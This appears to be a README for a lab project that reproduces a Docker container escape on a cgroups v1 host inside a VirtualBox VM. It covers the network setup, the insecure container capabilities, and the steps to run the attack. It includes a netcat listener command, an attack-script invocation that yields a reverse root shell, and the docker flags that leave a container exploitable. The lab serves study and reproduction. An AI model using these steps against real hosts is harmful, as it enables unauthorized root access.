# Installation

This document describes how to escape a Docker container on a vulnerable host by providing a Minimum Working Example (MWE) for running the exploit. The vulnerability considered in this project pertains to an insecure installation of container environments relying on cgroups v1, as well as a Docker container
running with certain capabilities. The attacker is assumed to have gained access to a container, and the exploit allows to break out from the container and obtain a root shell on the underlying host.

## Table of Contents
1. [Virtualized Infrastructure](#virtualized-infrastructure)
2. [Installing Dependencies](#installing-dependencies)
3. [Setting up the MWE](#setting-up-the-mwe)
4. [Notes](#notes)
5. [Running the Attack](#running-the-attack)

In order to reproduce the vulnerability and attack, the following components are installed and configured:
- A vulnerable GNU/Linux host running `cgroups v1`, with hostname `victim`.
- A Docker environment running an unprivileged container with certain root capabilities.

Since the exploit requires running a particular version of the Linux kernel (supporting cgroups v1), the vulnerable operating system needs to be virtualized. The vulnerable virtualized system is then configured to run containers, and a minimal container is provided as the exploit entrypoint.

The attack allows to gain privileged access to the vulnerable host by executing a malicious payload, which in this example is chosen to be a reverse shell.
In order for the reverse shell to work, the MWE must simulate a container exposed to the Internet. An illustration of the setup as well as networking is provided in the next section.

## Virtualized Infrastructure

![MWE network layout](assets/images/network.png)

*Network layout of the MWE.*

The outer layer of the infrastructure is a virtualization engine, which allows to virtualize a version of Debian GNU/Linux containing the vulnerability exploited in the attack. The vulnerable host is virtualized using Oracle Virtualbox, which is automatically installed and configured by the provided set up script.

The virtualbox host is equipped with two virtual network interfaces:
- A NAT interface that allows the virtualized system to access the Internet. This is required in order for the virtualized guest to be able to download and install software during setup, and is **not** used by the attack.
- A [host-only interface](https://docs.oracle.com/en/virtualization/virtualbox/6.0/user/network_hostonly.html) that will be used to expose the container, belonging to virtual network `192.168.58.0/24` and simulating the Internet.

The guest VM is connected both to the NATed network (in order to be able to install software from the Internet), as well as the internal host-only network. The guest VM is managed by ansible and is accessible via ssh on
`192.168.58.2` on tcp port `22`.

**Note:** *authenticating via ssh to the VM is only required by the setup script in order to configure the VM, install Docker and download container images, and is not required by the attack itself.*

The vulnerable VM runs a container environment, as well as container that serves as the entrypoint for the attack. The VM exposes TCP port `22` of the container to `192.168.58.2:2222` via DNAT port forwarding.

The container is managed by ansible, which is used to automate the attack. Since the exploit assumes that the attacker has access to the container, running the attack via ansible simulates the attacker entering the container via ssh. Importantly, the attack script does not need access to the underlying VM, but only to the container.


## Installing dependencies

The installation script assumes that localhost is running Debian GNU/Linux, and it makes use of ansible roles to install a full Virtualbox environment, configure a guest virtual machine, set up Docker inside the virtual machine, and finally run a container within the VM. In order for the setup script to work, the following dependencies must be met:
```bash
apt install lsb-release netcat-openbsd libcap2 openssh-client
```
Furthermore, to run ansible, a Python 3 interpreter is required
```bash
apt install python3-pip
```
Next, ansible (and some dependencies) should be installed and available in the PATH. This can be done via `pip`:

```bash
pip3 install -r requirements.txt
```
or via the system's package manager
```bash
apt install ansible python3-apt python3-netaddr
```
Finally, a RDP client is required for installing the VM base operating system
```bash
apt install vinagre
```

## Setting up the MWE

The provided `setup.sh` script installs and configures all required components to reproduce a MWE of the attack. The setup script performs the following actions:

1. Create a ssh key-pair in order to manage the virtual machine as well as the Docker container with ansible.
2. Install Virtualbox on localhost.
3. Create and configure the NAT as well as host-only interface.
4. Create a virtual machine and boot the Debian GNU/Linux installation ISO.

Once the virtual machine boots, the setup script pauses, and allows for installing Debian GNU/Linux on the newly created VM. 

![Setup script in action](assets/images/setup_script.png)

In order to access the VM, an RDP connection to `localhost:3389` needs to be established via any remote desktop client (such as `Vinagre`). 

![Remote desktop connection to localhost](assets/images/rdp.png)

Once connected, proceed to boot the installer

![Debian installation splash screen](assets/images/debian_install.png)

When installing the VM's operating system, the VM's network should be configured using DHCP and interface `enp0s3`

![Debian installation step of choosing network interface](assets/images/debian_network.png)

Furthermore, please create user `vmuser` with sudo rights, and note down the user's password. Finally, install `openssh-server` and conclude the installation.

![Debian installation step of choosing ssh server](assets/images/debian_ssh_server.png)

Once the Debian installation is complete, go back to the shell running the `setup.sh` script, and continue the installation.

The setup script will then proceed to configure the VM operating system, installing the Docker environment, and creating a Docker container, which will serve as entrypoint for the attack.

As a last step, the setup script tests that both VM and container are up and running

![Screenshot of the setup script's output upon completion](assets/images/setup_completed.png)

Once the setup is completed, it is possible to test that everything is working by authenticating to the container via ssh
```bash
ssh 192.168.58.2 -l root -p 2222 -i ansible/roles/ssh.configure/files/vm_user_ssh_key -o IdentitiesOnly=yes
```

![Screenshot of Alpine Docker container login](assets/images/alpine.png)

### Notes

* In order to ensure that the MWE is indeed minimal, the VM runs Debian GNU/Linux with cgroups v1, and the container environment runs a default Docker installation.
* The container image is a minimal Alpine with `openssh-server` installed and configured.
* The container runs with the following capabilities
```bash
 docker run -d --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE --cap-add=SYS_CHROOT --cap-add=SETUID --cap-add=SETGID --cap-add=SYS_ADMIN --cap-add=DAC_OVERRIDE --security-opt apparmor=unconfined
```
Importantly, `--cap-drop=ALL` drops all capabilities, while the following capabilities are added in order for ssh to be allowed to work
```bash
  --cap-add=NET_BIND_SERVICE --cap-add=SYS_CHROOT --cap-add=SETUID --cap-add=SETGID
```

Lastly, in order for the exploit to work, the following capabilities must be enabled, and `seccomp` must be disabled
```bash
   --cap-add=SYS_ADMIN --cap-add=DAC_OVERRIDE --security-opt apparmor=unconfined
```

## Running the attack

In order to run the attack, a reverse shell should be started on any IP reachable by the vulnerable container. The attack should work also if a proper public IP is provided.
```bash
nc -nlvp 4321
```

![Listener waiting for connection from the reverse shell](assets/images/listener.png)

To run the attack, simply pick the IP the reverse shell can connect to, as well as the port the listener is waiting connections on
```bash
./run_attack.sh $IP 4321
```
The attack script will first gather and print reconnaissance data, ensuring that the conditions for the exploit are met. The script will prompt for a `become password`. This is the sudo password of the user launching the attack from the ansible controller. The sudo password is required to run `capsh` and decode system capabilities as part of reconnaissance.

![Attack script reconnaissance phase](assets/images/reconnaissance.png)

If the exploration phase is successful, the script continues to perform the attack:

![Attack script performing the attack](assets/images/attack+cleanup.png)

Finally, if all worked as expected, the listener should have captured a reverse root shell on the victim VM!

![Attack successful](assets/images/success.png)
